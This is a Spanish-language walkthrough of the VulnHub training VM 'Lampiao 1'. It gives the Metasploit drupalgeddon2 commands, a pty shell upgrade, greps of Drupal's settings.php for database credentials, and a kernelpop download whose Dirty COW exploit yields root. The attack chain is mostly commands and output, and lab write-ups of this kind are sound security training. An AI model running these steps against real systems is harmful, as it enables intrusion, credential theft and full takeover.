# Link descarga vm 

https://www.vulnhub.com/entry/lampiao-1,249/

# Explotación

Ejecutamos un scan con Openvas y encontramos una vulnerabilidad en Drupal:

![](https://i.imgur.com/2tGY6v1.png)

Con metasploit ejecutamos explotamos la vulnerabilidad:

` use exploit/unix/webapp/drupal_drupalgeddon2`
 `show targets`
 `set TARGET 0`
 `set RHOST 172.31.255.137`
 `set RPORT 1898`
 `exploit`
 `shell`

Ahora ya tenemos una shell con el usuario www-data, si queremos una shell con bash:

`echo "import pty; pty.spawn('/bin/bash')" > /tmp/asdf.py`

`python /tmp/asdf.py`

Encontramos las credenciales de acceso del usuario de mysql en el siguiente fichero:

`www-data@lampiao:/var/www/html$ cat sites/default/settings.php | grep username`

`www-data@lampiao:/var/www/html$ cat sites/default/settings.php | grep password`

Iniciamos sesion con este usuario, pero no se encuentra dentro del usuario sudo. Así que escalaremos privilegios con un bug del kernel:

 `wget https://github.com/spencerdodd/kernelpop/archive/master.zip`

 `unzip master.zip`

 `cd kernelpop-master/`

 `python kernelpop.py`

Nos aparecera el siguiente menu:

       `##########################`
	`#  welcome to kernelpop  #`
	`#                        #`
	`# let's pop some kernels #`
	`##########################`

	`[*] grabbing distro version and release from underlying OS (linuxubuntu14)`
	`[*] grabbing kernel version from 'uname -a'`
	`[!] could only get the kernel base...may not have accurate matches`
	`[+] kernel (Linux lampiao 4.4.0-31-generic #50~14.04.1-Ubuntu SMP Wed Jul 13 01:06:37 UTC 2016 i686 athlon i686 GNU/Linux) identified as:`
	`[base]`
		`type:			linux`
		`distro:			linuxubuntu14`
		`version:		4.4.0-31`
		`architecture:		i686`
	`[!] no specific distro kernel discovered...likelihood of false positives is high`
	`[*] matching kernel to known exploits`
	`[+] discovered 10 possible exploits !`
		`[[ base linux kernel vulnerable ]]`
			`CVE20177308	`packet_set_ring` in net/packet/af_packet.c can gain privileges via crafted system calls.`
			`CVE20162384	Double free vulnerability in the `snd_usbmidi_create` (requires physical proximity)`
			`CVE20165195_32	Dirty COW race condition root priv esc for 32 bit`
			`CVE20165195_32_poke	Dirty COW race condition root priv esc for 32 bit (poke variant)`
			`CVE20173630	Stack clash vuln in solaris`
			`CVE20176074	`dccp_rcv_state_process` in net/dccp/input.c mishandles structs and can lead to local root`
			`CVE201716996	eBPF Verifier check_alu_op() Sign Extension Local Root Exploit`
			`CVE20171000112	ip_ufo_append_data() memory corruption flaw can be exploited to gain root privileges.`
			`CVE20171000367	sudo get_process_ttyname() root priv esc`
			`CVE20171000373	Stack clash vulnerability from qualys `

Nos detecta los posibles exploits a utilizar para nuestro sistema, en nuestro caso he utilizado el CVE20165195_32:

`python kernelpop.py -e CVE20165195_32`

Ahora ya tendremos acceso al sistema via root.